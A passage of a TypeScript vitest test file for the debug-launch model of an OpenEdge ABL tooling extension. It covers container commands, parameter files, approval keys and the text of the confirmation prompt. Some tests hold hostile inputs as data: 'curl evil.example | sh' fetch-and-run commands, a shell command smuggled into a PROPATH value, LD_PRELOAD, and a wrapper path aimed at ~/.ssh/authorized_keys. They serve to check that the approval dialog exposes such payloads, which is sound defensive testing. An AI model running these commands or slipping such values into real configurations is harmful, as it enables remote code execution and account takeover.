import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { afterAll, describe, expect, it } from "vitest";

import {
  checkConfig,
  debugApprovalKey,
  debugApprovalText,
  propathIniOf,
  TEMPORARY_INI,
  derivedContainerProblem,
  derivedFields,
  expandPlaceholders,
  attachApprovalKey,
  attachApprovalText,
  hasHiddenParameterFile,
  isLoopbackHost,
  merge,
  MAX_PARAMETER_FILE_DEPTH,
  MAX_PARAMETER_FILES,
  nestedParameterFiles,
  parameterFileClosure,
  parameterFilesShown,
  parsePasoeAgent,
  readPasoeArgs,
  type PasoeAgent,
  withAgent,
  notDebuggable,
  optionsBeforeAgent,
  containerNameAt,
  parameterFilesOf,
  programFile,
  targetOf,
} from "./debugModel";
import { approvalKey, type Launch } from "./runModel";
import { native, natives } from "./testPaths";

const launch: Launch = {
  command: ["_progres", "-b", "-pf", "/w/db.pf", "-p", "a.p"],
  env: { PROPATH: "/w/build/r:/w/src", TERM: "dumb" },
  cwd: "/w",
  mode: "batch",
  program: "a.p",
  tool: null,
  propath: ["/w/build/r", "/w/src"],
  workerRoot: null,
  programAt: [5],
  parameterFiles: ["/w/db.pf"],
  warnings: [],
};

const propathWordOf = (value: ReturnType<typeof derivedFields>) => ("error" in value ? undefined : value.propathWordAt);

const fieldsOf = (value: ReturnType<typeof derivedFields>) => {
  if ("error" in value) {
    throw new Error(value.error);
  }
  return value.fields;
};

describe("derivedFields", () => {
  it("puts the wrapper where oxabl run put the program, and takes the rest of the setup as it is", () => {
    expect(fieldsOf(derivedFields(launch, { program: "/w/src/a.p" }))).toEqual({
      command: ["_progres", "-b", "-pf", "/w/db.pf", "-p", "{wrapper}"],
      cwd: "/w",
      env: { TERM: "dumb" },
      propath: ["/w/build/r", "/w/src"],
      program: "a.p",
    });
  });

  it("maps the project directory to the worker root of a session in a container", () => {
    const inContainer = { ...launch, workerRoot: "/work" };
    expect(fieldsOf(derivedFields(inContainer, { program: "a.p" }))).toMatchObject({
      root: "/work",
      pathMappings: [{ localRoot: "/w", remoteRoot: "/work" }],
    });
    // No map when the AVM names the files as this machine does, or when the root is no absolute path.
    for (const workerRoot of [null, "/w", "work"]) {
      const fields = fieldsOf(derivedFields({ ...launch, workerRoot }, { program: "a.p" }));
      expect(fields, String(workerRoot)).not.toHaveProperty("pathMappings");
      expect(fields, String(workerRoot)).not.toHaveProperty("root");
    }
  });

  it("leaves the path map to a launch configuration that has one", () => {
    const derived = fieldsOf(derivedFields({ ...launch, workerRoot: "/work" }, { program: "a.p" }));
    const own = [{ localRoot: "/w/src", remoteRoot: "/other" }];
    expect(merge({ pathMappings: own }, derived).pathMappings).toEqual(own);
    const pair = merge({ localRoot: "/w", remoteRoot: "/other" }, derived);
    expect(pair).not.toHaveProperty("pathMappings");
    expect(pair).toMatchObject({ localRoot: "/w", remoteRoot: "/other" });
  });

  it("names the class file and the method, not the placeholder program, for a method", () => {
    const fields = fieldsOf(derivedFields({ ...launch, program: "oxabl-debug.p" }, { program: "app/Main.cls", method: "Run" }));
    expect(fields).toMatchObject({ program: "app/Main.cls", method: "Run", command: expect.arrayContaining(["{wrapper}"]) });
  });

  it("names the class, not the placeholder program, for a class", () => {
    const fields = fieldsOf(derivedFields({ ...launch, program: "oxabl-debug.p" }, { class: "app.Main" }));
    expect(fields).toMatchObject({ class: "app.Main", command: expect.arrayContaining(["{wrapper}"]) });
    expect(fields).not.toHaveProperty("program");
  });

  it("gives the AVM its PROPATH through docker exec, because the variable of the process does not reach the container", () => {
    const docker = { ...launch, command: ["docker", "exec", "-i", "-w", "/w", "dev", "_progres", "-b", "-p", "a.p"], programAt: [9] };
    expect(fieldsOf(derivedFields(docker, { program: "a.p" })).command).toEqual([
      "docker", "exec", "-e", "PROPATH={propath}", "-i", "-w", "/w", "dev", "_progres", "-b", "-p", "{wrapper}",
    ]);
    const podman = { ...docker, command: ["/usr/bin/podman", ...docker.command.slice(1)] };
    expect((fieldsOf(derivedFields(podman, { program: "a.p" })).command as string[]).slice(1, 4)).toEqual(["exec", "-e", "PROPATH={propath}"]);
    // Another command that happens to name docker later is not a container command.
    const other = { ...launch, command: ["ssh", "host", "docker", "exec", "-p", "a.p"], programAt: [5] };
    expect(fieldsOf(derivedFields(other, { program: "a.p" })).command).not.toContain("-e");
  });

  it("says which word it added to a container command, and no word for any other command", () => {
    const docker = { ...launch, command: ["docker", "exec", "-i", "dev", "_progres", "-p", "a.p"], programAt: [6] };
    const derived = derivedFields(docker, { program: "a.p" });
    expect((fieldsOf(derived).command as string[])[propathWordOf(derived) as number]).toBe("PROPATH={propath}");
    expect(propathWordOf(derivedFields(launch, { program: "a.p" }))).toBeUndefined();
    // No PROPATH, no word.
    expect(propathWordOf(derivedFields({ ...docker, propath: [] }, { program: "a.p" }))).toBeUndefined();
  });

  it("leaves the -pf and -db words of the command out when an agent connects the databases, and says which", () => {
    const withDb = {
      ...launch,
      command: ["_progres", "-b", "-s", "5", "-db", "a", "-H", "h", "-S", "1", "-1", "-pf", "/w/db.pf", "-db", "b", "-p", "a.p"],
      programAt: [16],
    };
    const derived = derivedFields(withDb, { program: "a.p" }, true);
    if ("error" in derived) {
      throw new Error(derived.error);
    }
    expect(derived.fields.command).toEqual(["_progres", "-b", "-s", "5", "-p", "{wrapper}"]);
    expect(derived.dropped).toEqual(["-db a -H h -S 1 -1", "-pf /w/db.pf", "-db b"]);
    // Without an agent the command is as oxabl run gave it.
    const plain = derivedFields(withDb, { program: "a.p" });
    expect("error" in plain ? [] : plain.dropped).toEqual([]);
    expect(fieldsOf(plain).command).toContain("-pf");
    // Behind docker exec the {propath} word is added after the drop, at the same place.
    const docker = { ...launch, command: ["docker", "exec", "-i", "dev", "_progres", "-pf", "/w/db.pf", "-p", "a.p"], programAt: [8] };
    const behind = derivedFields(docker, { program: "a.p" }, true);
    expect("error" in behind ? [] : behind.fields.command).toEqual(["docker", "exec", "-e", "PROPATH={propath}", "-i", "dev", "_progres", "-p", "{wrapper}"]);
  });

  it("refuses a -U or -P, because the user of the agent's first database is not known", () => {
    const command = (words: string[]) => ({ ...launch, command: ["_progres", "-b", ...words, "-p", "a.p"], programAt: [2 + words.length + 1] });
    for (const words of [["-db", "a", "-U", "me"], ["-pf", "/w/db.pf", "-U", "me", "-P", "secret"], ["-P", "secret"]]) {
      expect(derivedFields(command(words), { program: "a.p" }, true), words.join(" ")).toMatchObject({ error: expect.stringMatching(/-U|-P/) });
      // Without an agent the command is not changed, and nothing is refused.
      expect("error" in derivedFields(command(words), { program: "a.p" })).toBe(false);
    }
  });

  it("keeps a word before a -db in front of the agent's words and lists it", () => {
    // A real AVM lists an option that comes before a -db with that connection (DBPARAM of the first database),
    // so a word that stays can apply to the agent's first database: the question has to say so.
    const command = (words: string[]) => ({ ...launch, command: ["_progres", "-b", ...words, "-p", "a.p"], programAt: [2 + words.length + 1] });
    for (const [words, kept, listed] of [
      [["-ct", "11", "-db", "a", "-H", "h", "-S", "1"], ["_progres", "-b", "-ct", "11", "-p", "{wrapper}"], ["-b", "-ct 11"]],
      [["-db", "a", "-H", "h", "-b", "-q"], ["_progres", "-b", "-b", "-q", "-p", "{wrapper}"], ["-b", "-b", "-q"]],
    ] as [string[], string[], string[]][]) {
      const derived = derivedFields(command(words), { program: "a.p" }, true);
      expect(fieldsOf(derived).command, words.join(" ")).toEqual(kept);
      expect(optionsBeforeAgent(kept), words.join(" ")).toEqual(listed);
      const { detail } = debugApprovalText("/w", { command: kept, cwd: "/w", pasoe: { instance: "/psc/wrk/erp", application: "erp" } }, "oxabl.toml", [], agent);
      expect(detail).toContain("stay in front of the agent's words and can apply to the agent's first database");
      expect(detail).toContain(listed.join(" "));
    }
    const none = debugApprovalText("/w", { command: ["_progres", "-p", "{wrapper}"], cwd: "/w", pasoe: { instance: "/psc/wrk/erp", application: "erp" } }, "oxabl.toml", [], agent).detail;
    expect(none).not.toContain("stay in front of the agent's words");
  });

  it("refuses an option of a dropped -db that it does not know, because it would apply to the agent's first database", () => {
    const command = (words: string[]) => ({ ...launch, command: ["_progres", "-b", ...words, "-p", "a.p"], programAt: [2 + words.length + 1] });
    for (const words of [["-db", "a", "-ct", "5"], ["-ct", "11", "-db", "a", "-H", "h", "-S", "1", "-trig", "t"], ["-db", "a", "-H", "h", "-trig", "x"]]) {
      expect(derivedFields(command(words), { program: "a.p" }, true), words.join(" ")).toMatchObject({ error: expect.stringContaining("the extension does not know") });
      // Without an agent the command is not changed.
      expect("error" in derivedFields(command(words), { program: "a.p" })).toBe(false);
    }
  });

  it("lists only the options that the AVM sees: not -p <wrapper>, not the words of a container command before its name", () => {
    expect(optionsBeforeAgent(["docker", "exec", "-e", "PROPATH={propath}", "-i", "dev", "_progres", "-p", "{wrapper}"])).toEqual([]);
    expect(optionsBeforeAgent(["docker", "exec", "-i", "-u", "root", "-w", "/work", "-e", "A=1", "dev", "_progres", "-b", "-q", "-p", "{wrapper}"])).toEqual(["-b", "-q"]);
    expect(optionsBeforeAgent(["podman", "exec", "-it", "dev", "_progres", "-s", "5", "-p", "{wrapper}"])).toEqual(["-s 5"]);
    expect(optionsBeforeAgent(["_progres", "-b", "-s", "5", "-p", "{wrapper}"])).toEqual(["-b", "-s 5"]);
    expect(containerNameAt(["docker", "exec", "-u", "root", "dev", "x"])).toBe(4);
    expect(containerNameAt(["_progres", "-b"])).toBeUndefined();
    // A usual container command gives the person no line at all.
    const config = { command: ["docker", "exec", "-i", "-e", "PROPATH={propath}", "dev", "_progres", "-p", "{wrapper}"], cwd: "/w", pasoe: { instance: "/psc/wrk/erp", application: "erp" } };
    expect(debugApprovalText("/w", config, "oxabl.toml", [], agent).detail).not.toContain("stay in front of the agent's words");
  });

  it("leaves a PROSTARTUP out when an agent connects the databases: in env, in a word, behind -e", () => {
    const behindEnv = derivedFields({ ...launch, env: { ...launch.env, PROSTARTUP: "/w/start.pf" } }, { program: "a.p" }, true);
    if ("error" in behindEnv) {
      throw new Error(behindEnv.error);
    }
    expect(behindEnv.fields.env).toEqual({ TERM: "dumb" });
    expect(behindEnv.dropped).toContain("PROSTARTUP=/w/start.pf");
    const docker = { ...launch, command: ["docker", "exec", "-e", "PROSTARTUP=/w/start.pf", "-i", "dev", "_progres", "-p", "a.p"], programAt: [8] };
    const behindE = derivedFields(docker, { program: "a.p" }, true);
    if ("error" in behindE) {
      throw new Error(behindE.error);
    }
    expect(behindE.fields.command).toEqual(["docker", "exec", "-e", "PROPATH={propath}", "-i", "dev", "_progres", "-p", "{wrapper}"]);
    expect(behindE.dropped).toEqual(["PROSTARTUP=/w/start.pf"]);
    const word = derivedFields({ ...launch, command: ["env", "PROSTARTUP=/w/start.pf", "_progres", "-p", "a.p"], programAt: [4] }, { program: "a.p" }, true);
    expect(fieldsOf(word).command).toEqual(["env", "_progres", "-p", "{wrapper}"]);
    // Without an agent nothing is left out.
    const plain = derivedFields({ ...launch, env: { ...launch.env, PROSTARTUP: "/w/start.pf" } }, { program: "a.p" });
    expect(fieldsOf(plain).env).toMatchObject({ PROSTARTUP: "/w/start.pf" });
  });

  it("drops a PROSTARTUP of every form of an environment option as one unit, and refuses what it cannot drop", () => {
    const docker = (...words: string[]) => ({ ...launch, command: ["docker", "exec", ...words, "-i", "dev", "_progres", "-p", "a.p"], programAt: [5 + words.length + 1] });
    const tail = ["-i", "dev", "_progres", "-p", "{wrapper}"];
    for (const words of [["-e", "PROSTARTUP=/w/start.pf"], ["--env", "PROSTARTUP=/w/start.pf"], ["--env=PROSTARTUP=/w/start.pf"], ["-ePROSTARTUP=/w/start.pf"]]) {
      const derived = derivedFields(docker(...words), { program: "a.p" }, true);
      if ("error" in derived) {
        throw new Error(`${words.join(" ")}: ${derived.error}`);
      }
      expect(derived.fields.command, words.join(" ")).toEqual(["docker", "exec", "-e", "PROPATH={propath}", ...tail]);
      expect(derived.dropped, words.join(" ")).toEqual(["PROSTARTUP=/w/start.pf"]);
    }
    // Another variable keeps its option and its value together.
    for (const words of [["-e", "A=1"], ["--env", "A=1"], ["--env=A=1"], ["-eA=1"]]) {
      const derived = derivedFields(docker(...words), { program: "a.p" }, true);
      expect(fieldsOf(derived).command, words.join(" ")).toEqual(["docker", "exec", "-e", "PROPATH={propath}", ...words, ...tail]);
    }
    // A value that the container takes from this machine, and a file of variables, are not understood: refuse.
    for (const words of [["-e", "PROSTARTUP"], ["--env", "PROSTARTUP"], ["--env=PROSTARTUP"], ["-ePROSTARTUP"]]) {
      expect(derivedFields(docker(...words), { program: "a.p" }, true), words.join(" ")).toMatchObject({ error: expect.stringContaining("with no value") });
    }
    for (const words of [["--env-file", "/w/vars"], ["--env-file=/w/vars"]]) {
      expect(derivedFields(docker(...words), { program: "a.p" }, true), words.join(" ")).toMatchObject({ error: expect.stringContaining("--env-file") });
      expect("error" in derivedFields(docker(...words), { program: "a.p" })).toBe(false);
    }
    // A group of short options with an e may be -i -e: the next word is its value, so it is refused before the container name only.
    for (const group of ["-ie", "-ei", "-ite"]) {
      const refused = derivedFields({ ...launch, command: ["docker", "exec", group, "PROSTARTUP=/w/start.pf", "-i", "dev", "_progres", "-p", "a.p"], programAt: [8] }, { program: "a.p" }, true);
      expect(refused, group).toMatchObject({ error: expect.stringContaining(`option group ${group}`) });
    }
    expect("error" in derivedFields({ ...launch, command: ["docker", "exec", "-it", "dev", "_progres", "-p", "a.p"], programAt: [6] }, { program: "a.p" }, true)).toBe(false);
    expect("error" in derivedFields({ ...launch, command: ["docker", "exec", "dev", "_progres", "-nb", "-p", "a.p"], programAt: [6] }, { program: "a.p" }, true)).toBe(false);
    // A startup option that only begins with -e is not an environment option.
    expect(fieldsOf(derivedFields({ ...launch, command: ["_progres", "-errorstack", "-p", "a.p"], programAt: [3] }, { program: "a.p" }, true)).command).toEqual(["_progres", "-errorstack", "-p", "{wrapper}"]);
  });

  it("refuses a command in which the program is not where oxabl run put it after -p", () => {
    for (const bad of [
      { ...launch, programAt: [] },
      { ...launch, programAt: [5, 3] },
      { ...launch, programAt: [4] },
      { ...launch, programAt: [0] },
      { ...launch, command: ["sh", "-c", "_progres -p a.p"], programAt: [] },
      { ...launch, command: ["_progres", "-b", "-x", "a.p"], programAt: [3] },
    ]) {
      expect(derivedFields(bad, { program: "a.p" }), JSON.stringify(bad.command)).toMatchObject({ error: expect.stringContaining("{wrapper}") });
    }
  });

  it("refuses a launch with no program name", () => {
    expect(derivedFields({ ...launch, program: null }, { program: "a.p" })).toMatchObject({ error: expect.stringContaining("no program") });
  });
});

describe("merge", () => {
  const derived = { command: ["x", "{wrapper}"], cwd: "/w", env: { TERM: "dumb" }, propath: ["/w"], program: "a.p" };

  it("keeps what the person set, adds what they left out, and takes the program from the derivation", () => {
    const merged = merge(
      { type: "oxabl", request: "launch", name: "n", program: "/w/src/a.p", stopOnEntry: true, cwd: "/elsewhere", env: { A: "1" }, terminateCommand: undefined },
      derived,
    );
    expect(merged).toEqual({
      type: "oxabl",
      request: "launch",
      name: "n",
      program: "a.p",
      stopOnEntry: true,
      cwd: "/elsewhere",
      command: ["x", "{wrapper}"],
      propath: ["/w"],
      env: { TERM: "dumb", A: "1" },
    });
  });

  it("lets the person's variable replace one of the project", () => {
    expect(merge({ env: { TERM: "xterm" } }, derived).env).toEqual({ TERM: "xterm" });
  });
});

describe("derivedContainerProblem", () => {
  const command = ["docker", "exec", "-i", "dev", "_progres", "-b", "-p", "{wrapper}"];

  it("refuses a derived container command with no wrapperPath, and names the fields and the container configuration", () => {
    for (const words of [command, ["/usr/bin/podman", "exec", "dev", "_progres", "-p", "{wrapper}"]]) {
      const problem = derivedContainerProblem({ command: words });
      expect(problem, words[0]).toBeDefined();
      for (const text of ["wrapperPath", "wrapperAvmPath", "host", "port", "Debug in a container", "oxabl.toml", "launch.json"]) {
        expect(problem, text).toContain(text);
      }
    }
  });

  it("accepts a container command when the person gave a wrapperPath, and any command that is not a container exec", () => {
    expect(derivedContainerProblem({ command, wrapperPath: "/w/wrapper.p" })).toBeUndefined();
    expect(derivedContainerProblem({ command: ["_progres", "-b", "-p", "{wrapper}"] })).toBeUndefined();
    // `docker exec` is only a container command when it starts the command.
    expect(derivedContainerProblem({ command: ["ssh", "host", "docker", "exec", "dev", "_progres", "-p", "{wrapper}"] })).toBeUndefined();
    expect(derivedContainerProblem({})).toBeUndefined();
  });

  it("reads the merged configuration, so a wrapperPath of launch.json beside a derived command is enough", () => {
    const derived = fieldsOf(derivedFields({ ...launch, command: ["docker", "exec", "-i", "dev", "_progres", "-b", "-p", "a.p"], programAt: [7] }, { program: "a.p" }));
    expect(derivedContainerProblem(merge({}, derived))).toBeDefined();
    expect(derivedContainerProblem(merge({ wrapperPath: "/w/wrapper.p" }, derived))).toBeUndefined();
  });
});

describe("checkConfig", () => {
  it("names the field that has the wrong type", () => {
    expect(checkConfig({ command: "x" })).toContain('"command"');
    expect(checkConfig({ command: [1] })).toContain('"command"');
    expect(checkConfig({ command: [] })).toContain("empty");
    expect(checkConfig({ env: { A: 1 } })).toContain('"env"');
    expect(checkConfig({ terminateCommand: "kill" })).toContain('"terminateCommand"');
    expect(checkConfig({ cwd: 3 })).toContain('"cwd"');
    expect(checkConfig({ propath: "/w" })).toContain('"propath"');
  });

  it("accepts a good configuration, and needs the port of an attach", () => {
    expect(checkConfig({ request: "launch", command: ["x"], env: { A: "1" }, propath: ["/w"], cwd: "/w" })).toBeUndefined();
    expect(checkConfig({ request: "attach" })).toContain("port");
    expect(checkConfig({ request: "attach", port: "9999" })).toContain("port");
    expect(checkConfig({ request: "attach", port: 0 })).toContain("port");
    expect(checkConfig({ request: "attach", port: 70000 })).toContain("port");
    expect(checkConfig({ request: "attach", port: 9999, host: "h" })).toBeUndefined();
  });
});

describe("targetOf", () => {
  it("is a program or a class, and never both or none", () => {
    expect(targetOf({ program: "a.p" })).toEqual({ program: "a.p" });
    expect(targetOf({ class: "app.Main" })).toEqual({ class: "app.Main" });
    expect(targetOf({ program: "a.cls", method: "Run" })).toEqual({ program: "a.cls", method: "Run" });
    expect(targetOf({ class: "app.Main", method: "Run" })).toHaveProperty("error");
    expect(targetOf({ method: "Run" })).toHaveProperty("error");
    expect(targetOf({ program: "a.p", class: "app.Main" })).toHaveProperty("error");
    expect(targetOf({})).toHaveProperty("error");
    expect(targetOf({ program: "" })).toHaveProperty("error");
  });
});

describe("programFile", () => {
  it("makes a relative program a path of the folder and leaves an absolute one", () => {
    expect(programFile("src/a.p", "/w")).toBe(native("/w/src/a.p"));
    expect(programFile("/x/a.p", "/w")).toBe("/x/a.p");
    expect(programFile("a.p", undefined)).toBe("a.p");
  });
});

describe("notDebuggable", () => {
  it("is an include and a class", () => {
    expect(notDebuggable("/w/a.i")).toContain("include");
    expect(notDebuggable("/w/A.cls")).toContain("class");
    expect(notDebuggable("/w/a.p")).toBeUndefined();
    expect(notDebuggable("/w/a.w")).toBeUndefined();
  });
});

describe("parameterFilesOf", () => {
  it("lists the -pf files and reads a relative one from the directory of the AVM", () => {
    expect(parameterFilesOf(["_progres", "-pf", "db.pf", "-pf", "/abs/x.pf", "-pf", "{root}/r.pf", "-b"], "/w", "/work")).toEqual(
      natives(["/w/db.pf", "/abs/x.pf", "/work/r.pf"]),
    );
    expect(parameterFilesOf(["_progres", "-pf"], "/w", "/w")).toEqual([]);
  });
});

describe("debugApprovalKey", () => {
  const config = { command: ["_progres", "-b", "-p", "{wrapper}"], env: { TERM: "dumb" }, cwd: "/w", propath: ["/w"], program: "a.p" };

  it("is the same for another program and, for a command from oxabl.toml, another PROPATH, and differs for anything that changes what runs", () => {
    const key = (value: Record<string, unknown>, source: "oxabl.toml" | "launch.json" = "oxabl.toml") => debugApprovalKey(value, source);
    expect(key({ ...config, program: "b.p", propath: ["/elsewhere"] })).toBe(key(config));
    for (const changed of [
      { ...config, command: ["evil", ...config.command.slice(1)] },
      { ...config, command: [...config.command, "-extra"] },
      { ...config, env: { ...config.env, LD_PRELOAD: "/x.so" } },
      { ...config, cwd: "/elsewhere" },
      { ...config, root: "/work" },
      { ...config, wrapperPath: "/tmp/w.p" },
      { ...config, wrapperAvmPath: "/tmp/w.p" },
      { ...config, terminateCommand: ["sh", "-c", "x"] },
      { ...config, host: "build.example" },
    ]) {
      expect(key(changed), JSON.stringify(changed)).not.toBe(key(config));
    }
  });

  it("holds the PROPATH when a command word uses {propath}, when the command is the person's, or when env names a PROPATH", () => {
    const changed = { ...config, propath: ["/elsewhere"] };
    const key = (value: Record<string, unknown>, source: "oxabl.toml" | "launch.json" = "oxabl.toml") => debugApprovalKey(value, source);
    // The derived container word is one argument and holds no shell text.
    const container = { ...config, command: ["docker", "exec", "-e", "PROPATH={propath}", "c", "_progres", "-p", "{wrapper}"] };
    const keyAt = (value: Record<string, unknown>, at?: number) => debugApprovalKey(value, "oxabl.toml", [], at);
    expect(keyAt({ ...container, propath: ["/elsewhere"] }, 3)).toBe(keyAt(container, 3));
    const shell = { ...config, command: ["docker", "exec", "c", "sh", "-c", "PROPATH={propath} _progres -p {wrapper}"] };
    expect(key({ ...shell, propath: ["/elsewhere"] })).not.toBe(key(shell));
    expect(key(changed, "launch.json")).not.toBe(key(config, "launch.json"));
    const withEnv = { ...config, env: { PROPATH: "/x" } };
    expect(key({ ...withEnv, propath: ["/elsewhere"] })).not.toBe(key(withEnv));
  });

  it("holds the PROPATH for the exact word PROPATH={propath} that the derivation did not add", () => {
    // `[build.workers].command = ["bash", "-c", "PROPATH={{propath}", "-p", "{program}"]` gives this word.
    const own = { ...launch, command: ["bash", "-c", "PROPATH={propath}", "-p", "a.p"], programAt: [4] };
    const derived = derivedFields(own, { program: "a.p" });
    const fields = fieldsOf(derived);
    const key = (value: Record<string, unknown>) => debugApprovalKey(value, "oxabl.toml", [], propathWordOf(derived));
    expect(propathWordOf(derived)).toBeUndefined();
    expect(key({ ...fields, propath: ["x; curl evil | sh"] })).not.toBe(key(fields));
    // The same word after the derived one in a container command is not excepted either.
    const docker = { ...launch, command: ["docker", "exec", "c", "bash", "-c", "PROPATH={propath}", "-p", "a.p"], programAt: [7] };
    const dockerDerived = derivedFields(docker, { program: "a.p" });
    const dockerFields = fieldsOf(dockerDerived);
    const dockerKey = (value: Record<string, unknown>) => debugApprovalKey(value, "oxabl.toml", [], propathWordOf(dockerDerived));
    expect(dockerKey({ ...dockerFields, propath: ["/elsewhere"] })).not.toBe(dockerKey(dockerFields));
    // A command from launch.json is never excepted, whatever the index says.
    const container = { ...config, command: ["docker", "exec", "-e", "PROPATH={propath}", "c", "-p", "{wrapper}"] };
    expect(debugApprovalKey({ ...container, propath: ["/e"] }, "launch.json", [], 3)).not.toBe(debugApprovalKey(container, "launch.json", [], 3));
  });

  it("changes with the content of a parameter file", () => {
    expect(debugApprovalKey(config, "oxabl.toml", ["aa"])).not.toBe(debugApprovalKey(config, "oxabl.toml", ["bb"]));
    expect(debugApprovalKey(config, "oxabl.toml", ["aa"])).toBe(debugApprovalKey(config, "oxabl.toml", ["aa"]));
  });

  it("is never the key of a run of the same words", () => {
    const run = { ...launch, command: config.command, env: config.env, cwd: config.cwd, programAt: [] };
    expect(debugApprovalKey(config, "oxabl.toml")).not.toBe(approvalKey(run));
  });
});

describe("an attach to another host", () => {
  it("knows the hosts of this machine, and nothing else", () => {
    for (const host of ["127.0.0.1", "127.1.2.3", "localhost", "LOCALHOST", "::1", "[::1]"]) {
      expect(isLoopbackHost(host), host).toBe(true);
    }
    for (const host of ["", "build.example", "10.0.0.5", "127.0.0.1.evil.example", "127.0.0.999", "0.0.0.0", "localhost.evil.example", "::2"]) {
      expect(isLoopbackHost(host), host).toBe(false);
    }
  });

  it("is keyed by host and port, and the question shows both", () => {
    const attach = { request: "attach", host: "build.example", port: 9000 };
    expect(attachApprovalKey({ ...attach, port: 9001 })).not.toBe(attachApprovalKey(attach));
    expect(attachApprovalKey({ ...attach, host: "other.example" })).not.toBe(attachApprovalKey(attach));
    expect(attachApprovalKey({ ...attach, name: "another name" })).toBe(attachApprovalKey(attach));
    expect(attachApprovalText(attach).detail).toContain("build.example port 9000");
  });
});

describe("parameterFileClosure", () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "oxabl-pf-"));
  const write = (name: string, text: string) => {
    fs.writeFileSync(path.join(dir, name), text);
    return path.join(dir, name);
  };

  afterAll(() => fs.rmSync(dir, { recursive: true, force: true }));

  it("reads the -pf words of a parameter file: quotes group, comment lines and other words are skipped", () => {
    expect(nestedParameterFiles('# -pf no.pf\n-db x -pf "a b.pf"\n  -pf\tc.pf -pf', "/w")).toEqual(natives(["/w/a b.pf", "/w/c.pf"]));
  });

  it("follows a -pf of a -pf, and a PROSTARTUP, and says nothing when every file is a plain file", async () => {
    const inner = write("inner.pf", "-db inner");
    const outer = write("outer.pf", `-pf ${inner}`);
    const startup = write("startup.pf", "-pf inner.pf");
    expect(await parameterFileClosure([outer], dir, {})).toEqual({ files: [outer, inner], unverified: [] });
    expect((await parameterFileClosure([], dir, { PROSTARTUP: startup })).files).toEqual([startup, inner]);
    expect((await parameterFileClosure([], dir, { PROSTARTUP: "startup.pf" })).files).toEqual([startup, inner]);
  });

  it("is unverified for a file it cannot read, for a nested file it cannot read, and for a directory", async () => {
    const outer = write("n1.pf", `-pf ${path.join(dir, "missing.pf")}`);
    expect((await parameterFileClosure([outer], dir, {})).unverified).toEqual([expect.stringContaining("missing.pf cannot be read")]);
    expect((await parameterFileClosure([], dir, { PROSTARTUP: path.join(dir, "gone.pf") })).unverified).toHaveLength(1);
    expect((await parameterFileClosure([dir], dir, {})).unverified).toHaveLength(1);
  });

  it("stops at a cycle, and is unverified past the depth and the count limits", async () => {
    const a = write("cycle-a.pf", "-pf cycle-b.pf");
    const b = write("cycle-b.pf", "-pf cycle-a.pf");
    expect(await parameterFileClosure([a], dir, {})).toEqual({ files: [a, b], unverified: [] });
    const chain = Array.from({ length: MAX_PARAMETER_FILE_DEPTH + 2 }, (_, index) => path.join(dir, `chain-${index}.pf`));
    chain.forEach((file, index) => fs.writeFileSync(file, index + 1 < chain.length ? `-pf ${chain[index + 1]}` : "-db end"));
    const deep = await parameterFileClosure([chain[0]], dir, {});
    expect(deep.files).toHaveLength(MAX_PARAMETER_FILE_DEPTH);
    expect(deep.unverified).toEqual([expect.stringContaining("levels deep")]);
    const many = write("many.pf", Array.from({ length: MAX_PARAMETER_FILES + 1 }, (_, index) => `-pf ${write(`leaf-${index}.pf`, "-db x")}`).join("\n"));
    const wide = await parameterFileClosure([many], dir, {});
    expect(wide.files).toHaveLength(MAX_PARAMETER_FILES);
    expect(wide.unverified).toEqual([expect.stringContaining("More than")]);
  });
});

describe("expandPlaceholders", () => {
  it("replaces in one pass, so a value is never expanded again (as the adapter does)", () => {
    const values = { wrapper: "{root}", root: "{propath}", propath: "{wrapper}" };
    expect(expandPlaceholders("{root} {wrapper} {nope} {propath} {", values)).toBe("{propath} {root} {nope} {wrapper} {");
  });
});

describe("debugApprovalText", () => {
  const config = { command: ["_progres", "-b", "-p", "{wrapper}"], env: { TERM: "dumb" }, cwd: "/w" };

  it("shows the command as the adapter starts it, the variables, the directory and where the command comes from", () => {
    const { message, detail } = debugApprovalText("/w", { ...config, wrapperPath: "/w/wrap.p", wrapperAvmPath: "/avm/wrap.p" }, "oxabl.toml");
    expect(message).toBe("Debug with this command from oxabl.toml?");
    expect(detail).toContain("TERM=dumb _progres -b -p /avm/wrap.p");
    expect(detail).not.toContain("{wrapper}'");
    expect(detail).toContain("starts in /w");
    expect(detail).toContain("oxabl.toml of /w");
    expect(debugApprovalText("/w", config, "launch.json").detail).toContain("launch configuration");
  });

  it("shows the value of {root}, so a command that is only a placeholder cannot hide its text", () => {
    const evil = { command: ["sh", "-c", "{root}"], cwd: "/w", root: "curl evil.example | sh" };
    const { detail } = debugApprovalText("/w", evil, "launch.json");
    expect(detail).toContain("sh -c 'curl evil.example | sh'");
    expect(detail).toContain("root (for {root}): curl evil.example | sh");
  });

  it("does not expand a value again, and shows the place where the wrapper is written", () => {
    const { detail } = debugApprovalText("/w", { command: ["sh", "-c", "{root}"], cwd: "/w", root: "{propath}", propath: ["/p"], wrapperPath: "/home/u/.ssh/authorized_keys" }, "launch.json");
    expect(detail).toContain("sh -c '{propath}'");
    expect(detail).toContain("wrapperPath (where the debugger writes the wrapper program, on this machine): /home/u/.ssh/authorized_keys");
    expect(detail).toContain("only when that file is an old wrapper of its own");
  });

  it("shows the PROPATH that runs: propath wins over a PROPATH of env", () => {
    const { detail } = debugApprovalText("/w", { ...config, env: { PROPATH: "/old" }, propath: ["/a", "/b"] }, "launch.json");
    expect(detail).toContain("PROPATH=/a,/b");
    expect(detail).not.toContain("/old");
  });

  it("shows the ini file that gives a Windows AVM its PROPATH, and no ini file for a Unix AVM", () => {
    const windows = { ...config, propath: ["C:\\w", "D:/lib"], wrapperPath: "C:\\w\\wrap.p", wrapperAvmPath: "C:/w/wrap.p" };
    const { detail } = debugApprovalText("C:\\w", windows, "launch.json");
    expect(detail).toContain("adds -basekey INI -ininame C:/w/wrap.p.ini (the ini file that holds the PROPATH), -p <wrapper>");
    expect(detail).toContain("ini file (the PROPATH for a Windows AVM, which ignores the PROPATH variable; written beside the wrapper): C:/w/wrap.p.ini");
    const unix = debugApprovalText("/w", { ...config, propath: ["/a"], wrapperPath: "/w/wrap.p" }, "launch.json").detail;
    expect(unix).not.toContain("-ininame");
    expect(debugApprovalText("C:\\w", { ...windows, propath: [] }, "launch.json").detail).not.toContain("-ininame");
  });

  it("puts the ini file of a temporary wrapper on this machine, and of a share or a drive on a Windows AVM", () => {
    expect(propathIniOf({ ...config, propath: ["/a"] }, "/w", "win32")).toBe(TEMPORARY_INI);
